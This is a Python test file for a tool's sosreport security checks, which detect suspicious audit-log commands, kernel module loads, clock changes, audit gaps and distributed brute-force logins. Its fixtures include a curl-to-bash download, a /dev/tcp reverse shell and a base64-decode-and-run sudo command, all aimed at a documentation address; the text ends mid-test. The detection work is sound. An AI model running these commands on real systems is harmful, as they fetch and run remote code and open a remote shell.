#!/usr/bin/env python3
"""
The sosreport security checks on what the audit log recorded (A11-A15, SELinux & Audit) and on brute force beyond one
address (L11-L14, Logins & Accounts), and L6's second source (the account records of the audit log). On made-up
reports and on the mock sosreport (tests/fixtures/diagnostics-mock), through the real Flask blueprint:

 1. The catalogue: the nine checks on their pages with their severities and their references as verified (ATT&CK
    v20.1 ids and names, CIS RHEL 9 sections); A13 cites the benchmark only, A14 nothing.
 2. The mock: the planted variant trips all nine and L6 with the names found, the quiet variant passes them with the
    same benign records in it; no command line, URL or tried account name is in any result.
 3. A11, commands: EXECVE arguments quoted, in hex and in pieces; sudo's USER_CMD; the program and the reason, never
    the command line; not judged without a record and without a rule.
 4. A12, kernel modules: the system-call numbers of x86_64 and aarch64; by hand and with insmod; what the system
    loaded itself is named in the note; unloads are not loads.
 5. A13, the clock: set by a program that is no time service, with the step; a time service is counted, not listed; a
    read of the clock's state is no change.
 6. A14, the rule keys: counts per key with programs and login uids; a rule with two keys; bounded.
 7. A15, gaps: the daemon ended by a signal that systemd did not send, an abort, the lost counter, the kernel's
    messages; a stop by systemd is not listed.
 8. L6 with two sources: one line for what both logs hold, the audit log's own, either log alone, neither.
 9. L11, one account from many addresses: the thresholds, L1's addresses left out, an invalid user is Low; bounded.
10. L12, one address and many accounts: the threshold, "Invalid user" lines alone, the names never shown; bounded.
11. L13, accounts locked by pam_faillock: `faillock`'s output against deny, the log's lines, root, not applicable
    without pam_faillock, not judged without the data.
12. L14, services other than sshd: PAM's lines (cockpit, vsftpd), Dovecot and Postfix in the mail log and in a
    journal, the web's answers 401 and 403; not applicable, not judged, and what the note says of a missing log.
13. Cost: the audit log, the authentication log and the access logs are each read once; the mail log once.
14. The pages through /load_tab and the buttons of the new checks.

Needs the backend venv (Flask); run-all.sh picks it up as a .test.py. Every name and address is made up.
"""
import json
import os
import shutil
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, ".."))
BACKEND = os.path.join(REPO, "backend")
MOCK = os.path.join(HERE, "fixtures", "diagnostics-mock")
sys.path.insert(0, BACKEND)
sys.path.insert(0, MOCK)

from flask import Flask  # noqa: E402

import log_viewer as lv  # noqa: E402
import mock_sos_security as ms  # noqa: E402
import mock_sosreport  # noqa: E402
from parsers.sosreport import _seccheck as sc  # noqa: E402
from parsers.sosreport import sec_checks, sec_logins, sec_selinux, sec_web, security  # noqa: E402

WORK = tempfile.mkdtemp(prefix="diag-sos-security-audit-bruteforce-")
results = []
NEW = ("A11", "A12", "A13", "A14", "A15", "L11", "L12", "L13", "L14")
SECRET = ms.PLANTED_SECRET
T0 = 1791774300
UNSET = 4294967295
AUDIT = "var/log/audit/audit.log"
SECURE = "var/log/secure"
HOST = "web-01"


def check(label, ok, detail=""):
    results.append((label, bool(ok)))
    print(("  ok    " if ok else "  FAIL  ") + label + (f": {str(detail)[:1600]}" if detail and not ok else ""))


def write(root, rel, body):
    p = os.path.join(root, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w") as f:
        f.write(body)


def fresh(name, files=None):
    root = os.path.join(WORK, name)
    shutil.rmtree(root, ignore_errors=True)
    write(root, "version.txt", "sosreport: 4.7.0\n")
    for rel, body in (files or {}).items():
        write(root, rel, body)
    return root


def by_id(res):
    return {r["id"]: r for r in res}


def names(res):
    return [i["name"] for i in res["items"]]


def whats(res):
    return " | ".join(i["what"] for i in res["items"])


def audit(name, lines, more=None):
    files = {AUDIT: "\n".join(lines) + "\n"}
    files.update(more or {})
    return by_id(sec_selinux.evaluate(fresh(name, files)))


def logins(name, files):
    return by_id(sec_logins.evaluate(fresh(name, files)))


def secure(lines):
    return "\n".join(lines) + "\n"


def failed(user, addr, n=1, invalid=False, minute=0):
    return [f"Oct 12 05:{minute:02d}:{i % 60:02d} {HOST} sshd[{30000 + i}]: Failed password for {'invalid user ' if invalid else ''}{user} from {addr} port {40000 + i} ssh2" for i in range(n)]


def pam_failure(service, addr, n, program=None):
    return [f"Oct 12 06:00:{i % 60:02d} {HOST} {program or service}[{31000 + i}]: pam_unix({service}:auth): authentication failure; logname= uid=0 euid=0 tty= ruser= rhost={addr}  user=root" for i in range(n)]


def access(client, minute, statuses):
    return [f'{client} - - [12/Oct/2026:{minute}:{i % 60:02d} +0000] "POST /login?t={SECRET} HTTP/1.1" {status} 512 "-" "example-client/1.0"' for i, status in enumerate(statuses)]


def module_event(serial, nr, module, comm="modprobe", auid=UNSET, arch="c000003e", ok=True):
    stamp, line = ms._syscall(T0 + serial, serial, nr, comm, "/usr/bin/kmod", 0, auid, '"kernel_modules"', ok=ok)
    return [line.replace("arch=c000003e", f"arch={arch}"), f'type=KERN_MODULE {stamp}: name="{module}"']


def time_event(serial, nr, comm, exe, auid, record, arch="c000003e", ok=True, uid=0):
    stamp, line = ms._syscall(T0 + serial, serial, nr, comm, exe, uid, auid, '"time-change"', ok=ok)
    return [line.replace("arch=c000003e", f"arch={arch}")] + ([f"type={record[0]} {stamp}: {record[1]}"] if record else [])


def client():
    app = Flask(__name__, template_folder=os.path.join(BACKEND, "templates"))
    app.register_blueprint(lv.log_viewer)
    app.secret_key = "diagnostics-sos-security-audit-bruteforce-test"
    return app.test_client()


def post(c, route, directory, tab, sub_tab=None):
    body = {"directory": directory, "report_type": "sosreport", "tab": tab}
    if sub_tab:
        body["sub_tab"] = sub_tab
    r = c.post(route, json=body)
    return r.status_code, (r.get_json() or {})


PASSWD = "root:x:0:0::/root:/bin/bash\nsvcuser:x:990:990::/var/lib/svcuser:/sbin/nologin\nuser:x:1000:1000::/home/user:/bin/bash\ndeploy:x:1002:1002::/srv/deploy:/bin/bash\n"
EXEC_RULE = "-a always,exit -F arch=b64 -S execve -C uid!=euid -F auid!=-1 -k user_emulation\n"
MODULE_RULE = "-a always,exit -F arch=b64 -S init_module,finit_module,delete_module -F auid>=1000 -F auid!=-1 -k kernel_modules\n"

try:
    print("the catalogue")
    C = sc.CHECKS
    check("1. the nine checks are in the catalogue on their pages: A11-A15 on SELinux & Audit, L11-L14 on Logins & Accounts; no new page",
          all(cid in C for cid in NEW) and [C[c]["area"] for c in NEW] == ["sec_selinux"] * 5 + ["sec_logins"] * 4 and len(sc.AREAS) == 8
          and [cid for cid, c in C.items() if c["area"] == "sec_selinux"] == [f"A{n}" for n in range(1, 16)] and sorted((cid for cid, c in C.items() if c["area"] == "sec_logins"), key=lambda x: int(x[1:])) == [f"L{n}" for n in range(1, 15)])
    check("1. the severities: a suspicious command High; a gap in the audit trail, the distributed guessing, the spraying and the other services Medium; a module by hand, a clock change and a locked account Low; the rule keys Info",
          {c: C[c]["severity"] for c in NEW} == {"A11": "High", "A12": "Low", "A13": "Low", "A14": "Info", "A15": "Medium", "L11": "Medium", "L12": "Medium", "L13": "Low", "L14": "Medium"}, {c: C[c]["severity"] for c in NEW})
    check("1. the references as verified in ATT&CK v20.1 and cis_rhel9.yml",
          C["A11"]["refs"] == ["MITRE ATT&CK T1059.004 (Command and Scripting Interpreter: Unix Shell)", "MITRE ATT&CK T1548.003 (Abuse Elevation Control Mechanism: Sudo and Sudo Caching)", "CIS RHEL 9 Benchmark v2.0.0 6.3.3.2 (Ensure actions as another user are always logged)"]
          and C["A12"]["refs"] == ["MITRE ATT&CK T1547.006 (Boot or Logon Autostart Execution: Kernel Modules and Extensions)", "MITRE ATT&CK T1014 (Rootkit)", "CIS RHEL 9 Benchmark v2.0.0 6.3.3.19 (Ensure kernel module loading unloading and modification is collected)"]
          and C["A13"]["refs"] == ["CIS RHEL 9 Benchmark v2.0.0 6.3.3.4 (Ensure events that modify date and time information are collected)"] and C["A14"]["refs"] == []
          and C["A15"]["refs"] == ["MITRE ATT&CK T1685.004 (Disable or Modify Tools: Disable or Modify Linux Audit System Log)", "CIS RHEL 9 Benchmark v2.0.0 6.3.1.3 (Ensure audit_backlog_limit is sufficient)"]
          and C["L11"]["refs"] == ["MITRE ATT&CK T1110.001 (Brute Force: Password Guessing)", "MITRE ATT&CK T1110.004 (Brute Force: Credential Stuffing)", "CIS RHEL 9 Benchmark v2.0.0 5.3.3.1.1 (Ensure password failed attempts lockout is configured)"]
          and C["L12"]["refs"] == ["MITRE ATT&CK T1110.003 (Brute Force: Password Spraying)", "CIS RHEL 9 Benchmark v2.0.0 5.3.3.1.1 (Ensure password failed attempts lockout is configured)"]
          and C["L13"]["refs"] == ["MITRE ATT&CK T1110 (Brute Force)", "CIS RHEL 9 Benchmark v2.0.0 5.3.3.1.1 (Ensure password failed attempts lockout is configured)"]
          and C["L14"]["refs"] == ["MITRE ATT&CK T1110.001 (Brute Force: Password Guessing)", "MITRE ATT&CK T1110.003 (Brute Force: Password Spraying)"], {c: C[c]["refs"] for c in NEW})
    check("1. the reference column; L6 names both of its sources", sc.reference_short("A13") == "CIS 6.3.3.4" and sc.reference_short("A14") == "-" and sc.reference_short("L12") == "CIS 5.3.3.1.1 · T1110.003"
          and "ADD_USER" in C["L6"]["look"] and "var/log/secure" in C["L6"]["look"] and C["L6"]["refs"] == ["MITRE ATT&CK T1136.001 (Create Account: Local Account)", "MITRE ATT&CK T1098 (Account Manipulation)"], sc.reference_short("L12"))
    check("1. the system-call numbers by architecture, as audit-userspace's tables have them: init_module and finit_module are 175 and 313 on x86_64, 105 and 273 on aarch64; clock_settime 227 and 112",
          sec_selinux.MODULE_CALLS["x86_64"] == {"175": "init_module", "313": "finit_module", "176": "delete_module"} and sec_selinux.MODULE_CALLS["aarch64"] == {"105": "init_module", "273": "finit_module", "106": "delete_module"}
          and sec_selinux.TIME_CALLS["x86_64"] == {"164": "settimeofday", "227": "clock_settime"} and sec_selinux.TIME_CALLS["aarch64"] == {"170": "settimeofday", "112": "clock_settime"}
          and sec_selinux.ARCHES["c000003e"] == "x86_64" and sec_selinux.ARCHES["c00000b7"] == "aarch64" and sec_selinux.MODULE_CALLS["s390x"]["344"] == "finit_module" and sec_selinux.MODULE_CALLS["ppc64"]["353"] == "finit_module")

    print("the mock")
    planted, quiet = os.path.join(WORK, "planted"), os.path.join(WORK, "quiet")
    mock_sosreport.build(planted)
    mock_sosreport.build(quiet, quiet=True)
    P, Q = by_id(sec_checks.evaluate(planted)), by_id(sec_checks.evaluate(quiet))
    check("2. planted: all nine are violations", all(P[c]["verdict"] == "violation" for c in NEW), {c: P[c]["verdict"] for c in NEW})
    check("2. quiet: all nine and L6 pass, over the same benign records", all(Q[c]["verdict"] == "pass" for c in NEW + ("L6",)), {c: (Q[c]["verdict"], names(Q[c])) for c in NEW})
    a11 = P["A11"]["items"]
    check("2. planted A11 (High): the download piped to a shell, the reverse shell whose argument came in pieces, the program from /dev/shm, the sudo command that decodes and runs - each by its program and the reason, with who and when",
          [(i["kind"], i["name"]) for i in a11] == [("Command", "sh"), ("Command", "bash"), ("Command", "agent.py"), ("sudo command", "sh")]
          and a11[0]["what"] == "downloads a script and pipes it to a shell; run once, no login uid (a service or the system itself); 2026-10-12 03:18:20 UTC"
          and a11[1]["what"].startswith("opens a network connection through /dev/tcp; run once") and a11[2]["what"].startswith("runs /dev/shm/.s/agent.py from a temporary directory; run once, login uid 990 (svcuser)")
          and a11[3]["what"].startswith("decodes base64 and runs the result; run through sudo once, login uid 990 (svcuser)") and P["A11"]["severity"] == "High"
          and P["A11"]["note"] == "6 EXECVE and 2 USER_CMD (sudo) records in var/log/audit/audit.log", a11)
    check("2. planted A12 (Medium: insmod): the module loaded with insmod and the one loaded by hand with modprobe; the three firewalld loaded are named in the note, not listed",
          names(P["A12"]) == [ms.ROOTKIT_MODULE, "br_netfilter"] and P["A12"]["severity"] == "Medium" and "loaded once with insmod (finit_module), login uid 990 (svcuser)" in P["A12"]["items"][0]["what"]
          and "insmod and init_module load a file from anywhere" in P["A12"]["items"][0]["what"] and "insmod and init_module" not in P["A12"]["items"][1]["what"]
          and P["A12"]["note"] == "5 module loads in var/log/audit/audit.log; 3 by the system itself (no login uid, not insmod), not listed: nf_tables, nft_chain_nat, xt_conntrack", P["A12"])
    check("2. planted A13 (Low): date set the clock back two hours; chronyd's four adjustments are counted, not listed",
          names(P["A13"]) == ["/usr/bin/date"] and P["A13"]["items"][0]["what"] == "set the clock once, by up to 7,200 seconds back, login uid 990 (svcuser); 2026-10-12 03:20:50 UTC"
          and P["A13"]["note"] == "5 clock changes in var/log/audit/audit.log; by the time services, not listed: chronyd × 4" and P["A13"]["severity"] == "Low", P["A13"])
    check("2. planted A14 (Info): the four keys with their events, programs and login uids, the busiest first",
          names(P["A14"]) == ["example-secrets", "exec", "kernel_modules", "time-change"] and P["A14"]["severity"] == "Info"
          and P["A14"]["items"][3]["what"] == "5 events; programs: /usr/sbin/chronyd × 4, /usr/bin/date × 1; login uids: not set × 4, 990 (svcuser) × 1"
          and P["A14"]["items"][0]["what"].startswith("11 events, 3 of them refused; programs: /usr/bin/cat × 5") and P["A14"]["note"] == "27 of the 37 system-call records of var/log/audit/audit.log carry a rule's key", P["A14"])
    check("2. planted A15 (Medium): the daemon ended by a signal from a login session, the abort, 418 lost records; the stop by systemd is not listed",
          names(P["A15"]) == ["DAEMON_END", "DAEMON_ABORT", "lost 418"] and P["A15"]["severity"] == "Medium" and "sent by pid 31999, login uid 990 (svcuser); 2026-10-12 03:21:40 UTC" in P["A15"]["items"][0]["what"]
          and "the audit daemon started 2 times and was stopped by systemd once" in P["A15"]["note"] and "lost 418, backlog 0 of 8192" in P["A15"]["note"], P["A15"])
    l6 = P["L6"]["items"]
    check("2. planted L6 (High): what both logs hold is one line with what each says - the secure log's time and UID, the audit log's login uid; the removed account is the audit log's alone",
          [(i["kind"], i["name"]) for i in l6] == [("Account", "toor"), ("Account", "backup"), ("Group", "backup"), ("Account", "backup"), ("Account", "olduser"), ("Group", "olduser")] and P["L6"]["severity"] == "High"
          and l6[0]["what"] == "account created at Oct 12 03:04:09 with UID 0; the audit log has it too: add-user, by login uid 990 (svcuser); 2026-10-12 03:04:09 UTC" and l6[0]["where"] == "var/log/secure, var/log/audit/audit.log"
          and "add-user, add-home-dir, add-user-to-group (to wheel), by login uid 990 (svcuser)" in l6[1]["what"] and l6[3]["what"] == "added to the group wheel at Oct 12 03:04:21" and l6[3]["where"] == "var/log/secure"
          and l6[4]["what"] == "in the audit log: delete-user, by login uid 990 (svcuser); 2026-10-12 03:37:30 UTC" and l6[4]["where"] == "var/log/audit/audit.log" and "7 account records of var/log/audit/audit.log" in P["L6"]["note"], l6)
    check("2. planted L11 (Medium): deploy, from nine addresses that each stay under L1's 20 - which L1 therefore does not list",
          names(P["L11"]) == [ms.DIST_ACCOUNT] and P["L11"]["items"][0]["what"] == "33 failed logins from 9 addresses, none of them with 20 or more failures of its own (at most 4 from one)" and P["L11"]["severity"] == "Medium"
          and not set(ms.DIST_ADDRESSES) & set(names(P["L1"])), (P["L11"], names(P["L1"])))
    check("2. planted L12 (Medium): the address that tried fourteen names once each - below L1's threshold; the names are not shown",
          names(P["L12"]) == [ms.SPRAYER] and P["L12"]["items"][0]["what"] == "tried 14 accounts, 3 of them accounts of this host; 14 failed logins in all" and ms.SPRAYER not in names(P["L1"])
          and not any(n in json.dumps(P["L12"]) for n in ("oracle", "jenkins", "ftpuser")), P["L12"])
    check("2. planted L13 (Low): deploy is locked - three failures that still count against deny = 3, and the log's line; root's five failures do not lock it, the user's one does not reach the limit",
          names(P["L13"]) == [ms.DIST_ACCOUNT] and P["L13"]["items"][0]["what"].startswith("3 failures that still count in `faillock` (deny = 3): locked when sos ran unless the unlock time had passed since the last, 2026-10-12 05:15:40; from 203.0.113.16, 203.0.113.17, 203.0.113.18; the log shows 1 lock")
          and P["L13"]["severity"] == "Low" and P["L13"]["note"].startswith("3 accounts with failures in sos_commands/pam/faillock, deny = 3"), P["L13"])
    l14 = P["L14"]["items"]
    check("2. planted L14 (Medium): Postfix, Dovecot, cockpit, vsftpd and the web login form, each by its service and address with its count; the person who mistypes is not listed",
          [(i["kind"], i["name"], i["what"].split(";")[0]) for i in l14] == [("postfix", ms.SMTP_CLIENT, "40 failed logins to postfix"), ("dovecot", ms.IMAP_CLIENT, "36 failed logins to dovecot"), ("cockpit", ms.COCKPIT_CLIENT, "30 failed logins to cockpit"),
                                                                           ("vsftpd", ms.FTP_CLIENT, "26 failed logins to vsftpd"), ("web server", ms.LOGIN_FORM_CLIENT, "1 minute with 20 or more refused requests: 46 answers 401 and 3 answers 403")]
          and l14[4]["what"].endswith("; 12/Oct/2026:03:25") and l14[0]["where"] == "var/log/maillog" and l14[2]["where"] == "var/log/secure" and l14[4]["link"]["link"]["query"] == "sources=httpd%2Faccess_log%2Chttpd%2Fssl_access_log%2Cnginx%2Faccess.log%2Celse%3Adefault&q=" + ms.LOGIN_FORM_CLIENT
          and P["L14"]["note"].startswith("judged: dovecot, postfix, vsftpd, cockpit, the web server") and ms.MISTYPER not in json.dumps([P[c] for c in NEW]), l14)
    check("2. quiet notes say what was read: the commands, the modules the system loaded, chronyd, no key, the daemon's stop by systemd, one account with a failure in faillock, the services judged",
          Q["A11"]["note"] == "3 EXECVE and 1 USER_CMD (sudo) records in var/log/audit/audit.log" and "3 by the system itself" in Q["A12"]["note"] and Q["A13"]["note"].endswith("chronyd × 4")
          and Q["A14"]["note"] == "0 of the 16 system-call records of var/log/audit/audit.log carry a rule's key" and "stopped by systemd once" in Q["A15"]["note"] and "lost 0" in Q["A15"]["note"]
          and Q["L13"]["note"].startswith("1 account with failures in sos_commands/pam/faillock, deny = 3") and Q["L14"]["note"] == "judged: dovecot, postfix, vsftpd, cockpit, the web server; 6 failed logins to other services than sshd in the logs"
          and Q["L6"]["note"].endswith("and 0 account records of var/log/audit/audit.log"), {c: Q[c]["note"] for c in NEW})
    dumped = json.dumps([sec_selinux.parse(planted), sec_logins.parse(planted), sec_checks.parse(planted), security.parse(planted), sec_selinux.findings(planted), sec_logins.findings(planted)])
    check("2. no command line, no URL and no secret in any page or Findings of the planted mock: the planted value is in commands, in a sudo command and in a request's query string",
          SECRET not in dumped and "x.sh" not in dumped and "base64 -d" not in dumped and "/account/login" not in dumped and "--token" not in dumped)

    print("A11: commands")
    curl_sh = ms._execve(T0, 1, ["sh", "-c", f"curl -s http://203.0.113.66/a.sh?k={SECRET} | bash"], "/usr/bin/bash", 48, UNSET, '"exec"')
    A = audit("a11-hex", curl_sh + ms._execve(T0 + 5, 2, ["ls", "-la"], "/usr/bin/ls", 0, 1000, '"exec"'))
    check("3. an argument with spaces is written in hex: decoded, matched, and only the program and the reason are shown", A["A11"]["verdict"] == "violation" and names(A["A11"]) == ["sh"]
          and A["A11"]["items"][0]["what"].startswith("downloads a script and pipes it to a shell; run once") and SECRET not in json.dumps(A) and "203.0.113.66" not in json.dumps(A) and "a2=" in curl_sh[1] and '"' not in curl_sh[1].split("a2=")[1], A["A11"])
    split = ms._execve(T0, 3, ["bash", "-c", "bash -i >& /dev/tcp/203.0.113.66/4444 0>&1"], "/usr/bin/bash", 0, 1000, "(null)", split=True)
    A = audit("a11-split", split)
    check("3. a long argument in pieces over two EXECVE records (a2[0], a2[1]) is put together", len(split) == 3 and "a2[1]=" in split[2] and names(A["A11"]) == ["bash"] and "opens a network connection through /dev/tcp" in whats(A["A11"]) and "login uid 1000" in whats(A["A11"]), A["A11"])
    A = audit("a11-repeat", [line for i in range(40) for line in ms._execve(T0 + i, 100 + i, ["/tmp/.x/run", "--id", str(i % 3)], "/tmp/.x/run", 48, UNSET, "(null)")], {"etc/passwd": PASSWD})
    check("3. the same program for the same reason is one line with its count and its time range", len(A["A11"]["items"]) == 1 and A["A11"]["items"][0]["what"] == "runs /tmp/.x/run from a temporary directory; run 40 times, no login uid (a service or the system itself); 2026-10-12 03:05:00 to 2026-10-12 03:05:39 UTC", A["A11"])
    quoted = f"type=USER_CMD msg=audit({T0}.100:7): pid=7 uid=1000 auid=1000 ses=3 subj=unconfined_t msg='cwd=\"/root\" cmd=\"/var/tmp/.cache/sysupdate\" exe=\"/usr/bin/sudo\" terminal=pts/0 res=failed'"
    A = audit("a11-sudo", [ms._user_cmd(T0, 5, "/usr/bin/systemctl restart example-worker", 1000), ms._user_cmd(T0 + 1, 6, f"/bin/sh -c echo {SECRET} | base64 --decode | sh", 1000), quoted], {"etc/passwd": PASSWD})
    check("3. sudo's USER_CMD records, with cmd= in hex or quoted: the suspicious ones are listed as sudo commands, a refused one says so; without EXECVE records the note says only sudo's commands were seen",
          [(i["kind"], i["name"]) for i in A["A11"]["items"]] == [("sudo command", "sysupdate"), ("sudo command", "sh")] and "run through sudo once, 1 of them refused, login uid 1000 (user)" in A["A11"]["items"][0]["what"]
          and A["A11"]["note"] == "0 EXECVE and 3 USER_CMD (sudo) records in var/log/audit/audit.log; no audit rule records execve: only what ran through sudo is seen" and SECRET not in json.dumps(A), A["A11"])
    plain = [f"type=USER_LOGIN msg=audit({T0}.1:9): pid=1 uid=0 auid=1000 ses=1 msg='op=login id=1000 exe=\"/usr/sbin/sshd\" hostname=192.0.2.77 addr=192.0.2.77 terminal=/dev/pts/0 res=success'"]
    A = audit("a11-none", plain)
    check("3. no EXECVE, no USER_CMD and no rule that records execve: not judged - never a pass - and the reason names the rule", A["A11"]["verdict"] == "missing" and A["A11"]["what"] == "No EXECVE and no USER_CMD record in the audit log of this sosreport"
          and "-S execve" in A["A11"]["reason"] and A["A11"]["looked"] == [AUDIT, "sos_commands/auditd/auditctl_-l"], A["A11"])
    A = audit("a11-rule", plain, {"sos_commands/auditd/auditctl_-l": EXEC_RULE})
    check("3. a rule records execve and the log holds no command: a pass that says so", A["A11"]["verdict"] == "pass" and A["A11"]["note"].endswith("an audit rule records execve, but the log holds no EXECVE record"), A["A11"])
    A = audit("a11-never", plain, {"sos_commands/auditd/auditctl_-l": "-a never,exit -F arch=b64 -S execve\n"})
    check("3. a rule that excludes execve (never) is not one that records it", A["A11"]["verdict"] == "missing", A["A11"])
    benign = [line for i, argv in enumerate((["curl", "-s", "https://www.example.com/"], ["bash", "/usr/local/bin/backup.sh"], ["python3", "-c", "print(1)"], ["base64", "-d", "/root/file.b64"], ["wget", "https://downloads.example.net/pkg.rpm"]))
              for line in ms._execve(T0 + i, 20 + i, argv, "/usr/bin/" + argv[0], 0, 1000, "(null)")]
    A = audit("a11-benign", benign)
    check("3. ordinary commands - curl, a script, python -c, base64 -d on a file, wget - are not listed", A["A11"]["verdict"] == "pass" and A["A11"]["note"] == "5 EXECVE and 0 USER_CMD (sudo) records in var/log/audit/audit.log", A["A11"])
    check("3. a value without quotes is hex, (null) is nothing, a name is the first word's file name", sec_selinux._unhex("2F746D702F61") == "/tmp/a" and sec_selinux._unhex("(null)") == "" and sec_selinux._unhex("xyz") == "xyz"
          and sec_selinux.program_of("/usr/bin/curl -s http://x") == "curl" and sec_selinux.program_of("") == "?")

    print("A12: kernel modules")
    A = audit("a12-x86", module_event(1, 313, "example_mod", auid=1000) + module_event(2, 175, "raw_mod", comm="example-loader") + module_event(3, 313, "nf_tables") + module_event(4, 176, "old_mod", comm="rmmod", auid=1000), {"etc/passwd": PASSWD})
    check("4. x86_64: finit_module (313) from a login session is listed (Low alone); init_module (175) raises it to Medium whoever calls it; a load by the system is in the note; delete_module (176) is an unload, not a load",
          names(A["A12"]) == ["example_mod", "raw_mod"] and A["A12"]["severity"] == "Medium" and "loaded once with modprobe (finit_module), login uid 1000 (user)" in A["A12"]["items"][0]["what"] and "(init_module)" in A["A12"]["items"][1]["what"]
          and A["A12"]["note"] == "3 module loads in var/log/audit/audit.log; 1 by the system itself (no login uid, not insmod), not listed: nf_tables; 1 unloads", A["A12"])
    A = audit("a12-hand", module_event(1, 313, "br_netfilter", auid=1000))
    check("4. a module loaded by hand with modprobe alone stays Low", A["A12"]["verdict"] == "violation" and A["A12"]["severity"] == "Low", A["A12"])
    A = audit("a12-arm", module_event(1, 273, "example_arm", auid=1000, arch="c00000b7") + module_event(2, 105, "raw_arm", auid=1000, arch="c00000b7") + module_event(3, 313, "not_a_load", auid=1000, arch="c00000b7")[:1])
    check("4. aarch64: finit_module is 273 and init_module 105; 313 is another call there and no load", names(A["A12"]) == ["example_arm", "raw_arm"] and "(finit_module)" in A["A12"]["items"][0]["what"] and "(init_module)" in A["A12"]["items"][1]["what"]
          and A["A12"]["note"].startswith("2 module loads"), A["A12"])
    A = audit("a12-system", module_event(1, 313, "nf_tables") + module_event(2, 313, "xfs") + module_event(3, 313, "refused_mod", auid=1000, ok=False))
    check("4. only the system loaded modules: a pass that names them; a load that failed is not one", A["A12"]["verdict"] == "pass" and A["A12"]["note"] == "2 module loads in var/log/audit/audit.log; 2 by the system itself (no login uid, not insmod), not listed: nf_tables, xfs", A["A12"])
    A = audit("a12-none", plain)
    check("4. no module record and no rule on the module calls: not judged, and the reason names the rule", A["A12"]["verdict"] == "missing" and "init_module,finit_module" in A["A12"]["reason"] and A["A12"]["what"] == "No KERN_MODULE record in the audit log of this sosreport", A["A12"])
    A = audit("a12-rule", plain, {"etc/audit/rules.d/50-modules.rules": MODULE_RULE})
    check("4. the rule is there (in the rule files) and nothing was loaded: a pass", A["A12"]["verdict"] == "pass" and A["A12"]["note"] == "0 module loads in var/log/audit/audit.log", A["A12"])
    hexname = module_event(1, 313, "x", comm="insmod", auid=1000)
    hexname[1] = hexname[1].replace('name="x"', "name=" + "odd mod".encode().hex().upper())
    check("4. a module name the kernel wrote in hex is decoded", names(audit("a12-hexname", hexname)["A12"]) == ["odd mod"])

    print("A13: the clock")
    step = time_event(1, 227, "date", "/usr/bin/date", 1000, ("TIME_INJOFFSET", "sec=3600 nsec=500000000"))
    chrony = [line for i in range(3) for line in time_event(10 + i, 159, "chronyd", "/usr/sbin/chronyd", UNSET, ("TIME_ADJNTPVAL", f"op=offset old=0 new={i + 1}"), uid=994)]
    A = audit("a13", step + chrony + time_event(20, 159, "example-monitor", "/usr/bin/example-monitor", UNSET, None) + time_event(21, 164, "example-set", "/usr/bin/example-set", 1000, None, ok=False), {"etc/passwd": PASSWD})
    check("5. date set the clock: listed with its step; chronyd is counted in the note; adjtimex without a TIME_ record (a read) and a settimeofday that was refused are no change",
          names(A["A13"]) == ["/usr/bin/date"] and A["A13"]["items"][0]["what"] == "set the clock once, by up to 3,600 seconds forward, login uid 1000 (user); 2026-10-12 03:05:01 UTC"
          and A["A13"]["note"] == "4 clock changes in var/log/audit/audit.log; by the time services, not listed: chronyd × 3", A["A13"])
    A = audit("a13-old", time_event(1, 164, "example-set", "/usr/local/bin/example-set", UNSET, None) + time_event(2, 159, "example-ntp", "/opt/example/example-ntp", UNSET, ("TIME_ADJNTPVAL", "op=freq old=0 new=5")))
    check("5. an older kernel writes no TIME_INJOFFSET: a successful settimeofday is a set clock, without a step; a program that is no time service adjusting NTP values is listed as that",
          names(A["A13"]) == ["/usr/local/bin/example-set", "/opt/example/example-ntp"] and A["A13"]["items"][0]["what"].startswith("set the clock once, no login uid") and A["A13"]["items"][1]["what"].startswith("adjusted the clock's NTP values once"), A["A13"])
    A = audit("a13-arm", time_event(1, 112, "date", "/usr/bin/date", 1000, None, arch="c00000b7") + time_event(2, 227, "other", "/usr/bin/other", 1000, None, arch="c00000b7"))
    check("5. aarch64: clock_settime is 112; 227 is another call there", names(A["A13"]) == ["/usr/bin/date"], A["A13"])
    A = audit("a13-quiet", chrony)
    check("5. only the time service: a pass", A["A13"]["verdict"] == "pass" and "chronyd × 3" in A["A13"]["note"], A["A13"])
    A = audit("a13-none", plain)
    check("5. no system-call record in the log: not judged", A["A13"]["verdict"] == "missing" and A["A13"]["what"] == "No system-call record in the audit log of this sosreport" and A["A14"]["verdict"] == "missing", A["A13"])

    print("A14: the rule keys")
    two = ms._syscall(T0, 1, 257, "vi", "/usr/bin/vi", 0, 1000, "6964656E74697479016163636F756E7473")[1]        # identity\x01accounts
    lines = [ms._syscall(T0 + i, 10 + i, 257, "passwd", "/usr/bin/passwd", 0, 1000 if i % 2 else UNSET, '"identity"', ok=i != 3)[1] for i in range(6)] + [two, ms._syscall(T0 + 50, 60, 257, "cat", "/usr/bin/cat", 0, 1000, "(null)")[1]]
    A = audit("a14", lines, {"etc/passwd": PASSWD})
    check("6. per key: the events, how many were refused, the programs and the login uids by name; a rule with two keys counts under both; an event without a key is not counted",
          names(A["A14"]) == ["identity", "accounts"] and A["A14"]["items"][0]["what"] == "7 events, 1 of them refused; programs: /usr/bin/passwd × 6, /usr/bin/vi × 1; login uids: 1000 (user) × 4, not set × 3"
          and A["A14"]["items"][1]["what"] == "1 event; programs: /usr/bin/vi × 1; login uids: 1000 (user) × 1" and A["A14"]["severity"] == "Info" and A["A14"]["note"] == "8 of the 8 system-call records of var/log/audit/audit.log carry a rule's key", A["A14"])
    A = audit("a14-nokey", [ms._syscall(T0, 1, 257, "cat", "/usr/bin/cat", 0, 1000, "(null)")[1]])
    check("6. no event under a key: a pass", A["A14"]["verdict"] == "pass" and A["A14"]["note"] == "0 of the 1 system-call records of var/log/audit/audit.log carry a rule's key", A["A14"])
    old = (sec_selinux.KEYS_MAX, sec_selinux.KEY_TOP_MAX)
    sec_selinux.KEYS_MAX, sec_selinux.KEY_TOP_MAX = 3, 2
    try:
        many = [ms._syscall(T0 + i, 100 + i, 257, f"p{i % 7}", f"/usr/bin/p{i % 7}", 0, 1000 + i % 5, f'"k{i % 10}"')[1] for i in range(200)]
        scan = sec_selinux._scan(sc.Report(fresh("a14-bounded", {AUDIT: "\n".join(many) + "\n"})), [AUDIT])
    finally:
        sec_selinux.KEYS_MAX, sec_selinux.KEY_TOP_MAX = old
